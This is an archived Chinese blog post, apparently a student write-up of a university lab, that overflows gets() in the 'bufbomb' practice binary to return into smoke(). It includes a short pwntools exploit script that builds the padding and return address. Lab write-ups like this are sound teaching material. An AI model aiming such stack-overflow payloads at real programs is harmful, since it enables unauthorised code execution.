---
title: 深渊大学 OS PA
author: i
blog_name: Zoee
blog_url: https://i.cauchy.top/
source_url: https://i.cauchy.top/2023/05/szu-os-pa
published_at: '2023-05-15'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CS
- PWN
summary: 一点点汇编知识 如何得知 char 开了多大 sub 是一个指令，用于执行减法操作。它的作用是将一个操作数的值减去另一个操作数，并将结果存储到指定的目的地。 esp 是啥寄存器 栈指针寄存器 当前栈顶
license: 版权归原作者所有
content_hash: sha256:95bbf413f71ac1970539950fc12474cf61b5f18a862db08dd7d0686f5c0f1756
---

> **原文标题**：深渊大学 OS PA
> **作者 / 博客**：i（[Zoee](https://i.cauchy.top/)）
> **原文链接**：<https://i.cauchy.top/2023/05/szu-os-pa>
> **发布日期**：2023-05-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

May 15, 2023

[#CS](/tags/CS/)
[#PWN](/tags/PWN/)

2 min read

目录

## 一点点汇编知识

#### 如何得知 `char` 开了多大

> `sub` 是一个指令，用于执行减法操作。它的作用是将一个操作数的值减去另一个操作数，并将结果**存储**到指定的目的地。

#### `esp` 是啥寄存器

> 栈指针寄存器 当前栈顶

#### `ebp` 是啥寄存器

> base寄存器 栈底

---

## 题目要求：返回到 `smoke()`

#### `objdump` 看一下 `smoke()` 地址

![](./images/01.webp)

##### 记录下来 `08048eb0`

#### 接着查看造成溢出的 `gets()` 所写入的变量大小，标注的地方便为开 `char` 的大小

![](./images/02.webp)

#### 本实验中，`bufbomb` 中的 `test()` 函数将会调用 `getbuf()` 函数，`getbuf()` 函数再调用 `gets()` 从标准输入设备读入字符串。

#### exp

```
from pwn import *
from elftools.elf.elffile import ELFFile

path = './bufbomb'
elf = ELF(path)
io = process([path,'-t','123'])
# io = process('./bufbomb -t 123', shell = True)

def eat():
    print(io.recvline())

for _ in range(2):
    eat()
# print(int(0x28)) # 偏移
# ida查看栈帧
payload = cyclic(0x18 + 0x4) + p32(0x08048eb0) # big2lit

# 发送payload
io.sendline(payload)
eat()
io.interactive() # 把io给用户
```

#### 如图所示

![](./images/03.webp)

##### solve~

[#CS](/tags/CS/)
[#PWN](/tags/PWN/)

### Similar articles:

- [侧信道和嵌入式访问控制](/2023/03/side-channels/)
- [PWN 入门](/2023/03/pwn-newbie/)
- [证书链](/2023/02/zheng-shu-lian/)
- [操作系统：设计与实现 蒋炎岩](/2023/02/os/)
